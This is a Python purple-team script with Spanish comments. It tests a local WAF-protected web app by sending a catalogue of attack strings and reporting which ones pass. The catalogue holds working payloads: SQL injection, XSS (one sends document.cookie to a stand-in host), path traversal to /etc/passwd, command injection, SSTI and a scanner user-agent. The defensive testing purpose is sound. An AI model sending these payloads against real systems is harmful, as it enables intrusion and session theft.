#!/usr/bin/env python3
"""
emulador_amenazas.py - EMULACION DE AMENAZAS (defensa proactiva / purple team).

Idea: no esperar a que llegue el atacante. Generamos NOSOTROS un catalogo de
amenazas conocidas (como hace MITRE ATT&CK / Atomic Red Team, pero para web) y
las lanzamos contra la Fortaleza para COMPROBAR, de antemano, que cada capa las
caza. Si alguna PASA, es un hueco que tapamos antes de exponer la web.

Cada amenaza se lanza desde una IP publica distinta (para aislarla y que no se
contaminen entre si con baneos). Al final: cobertura % y LISTA DE HUECOS.

    TRUSTED_PROXIES=127.0.0.1 python3 app.py      # (en otra terminal)
    python3 emulador_amenazas.py                  # pasa; sale 0 si todo cubierto

Codigo de salida != 0 si alguna amenaza no fue bloqueada -> util como chequeo
previo (pre-flight) antes de desplegar. Uso EXCLUSIVO sobre localhost.
"""
import urllib.request, urllib.parse, urllib.error, json, sys, time

URL = "http://localhost:8000"

from urllib.parse import urlparse as _up
if _up(URL).hostname not in ("localhost", "127.0.0.1", "::1"):
    raise SystemExit("Solo para el laboratorio local (localhost). Abortado.")

Q = lambda p: urllib.parse.quote(p, safe="")

# ---- CATALOGO DE AMENAZAS -------------------------------------------------
# (nombre, tecnica, path/query).  Cada una deberia ser cazada por alguna capa.
AMENAZAS = [
    ("SQLi union clasica",        "SQLi",      "/buscar?q=" + Q("' UNION SELECT user,pass FROM users--")),
    ("SQLi booleana",             "SQLi",      "/buscar?q=" + Q("1' OR '1'='1")),
    ("SQLi ciega temporal",       "SQLi",      "/buscar?q=" + Q("1' AND SLEEP(5)-- -")),
    ("SQLi con comentario /**/",  "SQLi-evas", "/buscar?q=" + Q("1 UNION/**/SELECT/**/pass/**/FROM/**/users")),
    ("SQLi doble-URL-encode",     "SQLi-evas", "/buscar?q=" + Q("%2527%2520OR%25201%253D1")),
    ("XSS script basico",         "XSS",       "/coment?c=" + Q("<script>alert(1)</script>")),
    ("XSS atributo onerror",      "XSS",       "/coment?c=" + Q("<img src=x onerror=alert(document.cookie)>")),
    ("XSS svg onload",            "XSS",       "/coment?c=" + Q("<svg/onload=alert(1)>")),
    ("XSS robo de cookie",        "XSS",       "/coment?c=" + Q("<script>new Image().src='http://x/'+document.cookie</script>")),
    ("Path traversal /etc/passwd","Traversal", "/perfil?id=" + Q("../../../../etc/passwd")),
    ("Traversal codificado",      "Traversal", "/perfil?id=" + Q("..%2f..%2f..%2fetc%2fpasswd")),
    ("Traversal Windows",         "Traversal", "/perfil?id=" + Q("..\\..\\..\\windows\\win.ini")),
    ("Inyeccion de comando",      "CMDi",      "/buscar?q=" + Q("; cat /etc/passwd")),
    ("Inyeccion con pipe",        "CMDi",      "/buscar?q=" + Q("| whoami")),
    ("Plantilla SSTI",            "SSTI",      "/buscar?q=" + Q("{{7*7}}")),
    ("Cebo: fichero .env",        "Recon",     "/.env"),
    ("Cebo: wp-login",            "Recon",     "/wp-login.php"),
    ("Cebo: panel admin",         "Recon",     "/admin.php"),
    ("Escaner por User-Agent",    "Scanner",   "__UA__"),   # caso especial: UA de sqlmap
]

MOTIVO_CAPA = {
    "waf_sqli": "Capa 2 · WAF (firma SQLi)", "waf_xss": "Capa 2 · WAF (firma XSS)",
    "waf_traversal": "Capa 2 · WAF (firma traversal)", "waf_cmdi": "Capa 2 · WAF (firma CMDi)",
    "waf_ssti": "Capa 2 · WAF (firma SSTI)", "scanner": "Capa 2 · WAF (User-Agent)",
    "ia_anomalia": "Capa 2 · IA (anomalia)", "honeytoken": "Capa 4 · Trampa (cebo)",
}

def pedir(path, ip, ua="Mozilla/5.0"):
    if path == "__UA__":
        path, ua = "/", "sqlmap/1.7"
    req = urllib.request.Request(URL + path,
          headers={"User-Agent": ua, "X-Forwarded-For": ip})
    try:
        return urllib.request.urlopen(req, timeout=10).status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:
        return f"err:{e}"

def expedientes():
    try:
        return {d["ip"]: d for d in json.loads(
            urllib.request.urlopen(URL + "/api/ataques", timeout=8).read())}
    except Exception:
        return {}

def main():
    print(f"\n=== EMULACION DE AMENAZAS contra la Fortaleza ({URL}) ===")
    print("Lanzo yo las amenazas conocidas y compruebo que cada capa las caza.\n")

    # Probe de confianza de proxy
    pedir("/", "198.18.7.7")
    if "198.18.7.7" not in expedientes() and "127.0.0.1" in expedientes():
        print("  AVISO: el servidor no confia en X-Forwarded-For. Arranca con:")
        print("         TRUSTED_PROXIES=127.0.0.1 python3 app.py\n")

    bloqueadas, huecos = [], []
    print(f"  {'AMENAZA':<30} {'TECNICA':<11} RESULTADO")
    print("  " + "-" * 64)
    for i, (nombre, tecnica, path) in enumerate(AMENAZAS):
        ip = f"185.100.{50 + i // 254}.{1 + i % 254}"   # IP publica unica por amenaza
        st = pedir(path, ip)
        exp = expedientes().get(ip, {})
        motivo = exp.get("ultimo")
        cazada = (st == 403) or (motivo is not None)
        if cazada:
            capa = MOTIVO_CAPA.get(motivo, f"bloqueada ({st})")
            bloqueadas.append((nombre, capa))
            print(f"  {nombre:<30} {tecnica:<11} ✔ {capa}")
        else:
            huecos.append((nombre, tecnica, st))
            print(f"  {nombre:<30} {tecnica:<11} ✘ PASO (status {st})  <-- HUECO")
        time.sleep(0.12)

    tot = len(AMENAZAS)
    cob = len(bloqueadas) * 100 // tot
    print("\n  " + "=" * 64)
    print(f"  COBERTURA: {len(bloqueadas)}/{tot} amenazas bloqueadas ({cob}%)")
    if huecos:
        print(f"\n  HUECOS A TAPAR ({len(huecos)}):")
        for nombre, tecnica, st in huecos:
            print(f"    - {nombre} ({tecnica}) paso con status {st}")
        print("\n  Accion: añade una firma al WAF o reentrena la IA y repite.")
    else:
        print("\n  Sin huecos: todas las amenazas conocidas quedan cubiertas.")
    print()
    sys.exit(0 if not huecos else 1)

if __name__ == "__main__":
    main()
